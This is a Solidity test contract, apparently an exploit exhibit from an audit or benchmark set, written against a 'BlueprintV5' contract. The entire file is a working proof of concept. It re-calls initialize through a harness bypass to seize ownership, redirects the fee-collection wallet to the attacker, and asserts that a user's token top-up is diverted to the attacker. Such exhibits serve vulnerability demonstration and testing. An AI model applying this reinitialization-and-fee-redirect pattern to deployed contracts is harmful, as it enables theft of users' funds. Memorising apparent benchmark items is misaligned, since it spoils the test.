// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_199_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA11CE);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Attempt to re-initialize and claim ownership.
        bytes memory data = abi.encodeCall(BlueprintV5.initialize, ());
        bool ok = _bypass("reinitOwnership", address(blueprint), data);
        assertTrue(ok, "reinitialization did not succeed");

        // If reinit succeeded, attacker is owner and can redirect fees.
        vm.prank(attacker);
        blueprint.setFeeCollectionWalletAddress(attacker);

        vm.prank(attacker);
        blueprint.addPaymentAddress(address(mockToken));

        vm.prank(attacker);
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Trigger a payment flow; fees should route to attacker.
        address user = address(0xBEEF);
        mockToken.mint(user, 100e18);
        vm.prank(user);
        mockToken.approve(address(blueprint), 100e18);

        uint256 beforeBal = mockToken.balanceOf(attacker);
        vm.prank(user);
        blueprint.userTopUp(address(mockToken), 100e18);
        uint256 afterBal = mockToken.balanceOf(attacker);

        assertGt(afterBal, beforeBal, "fees not redirected to attacker");
    }
}
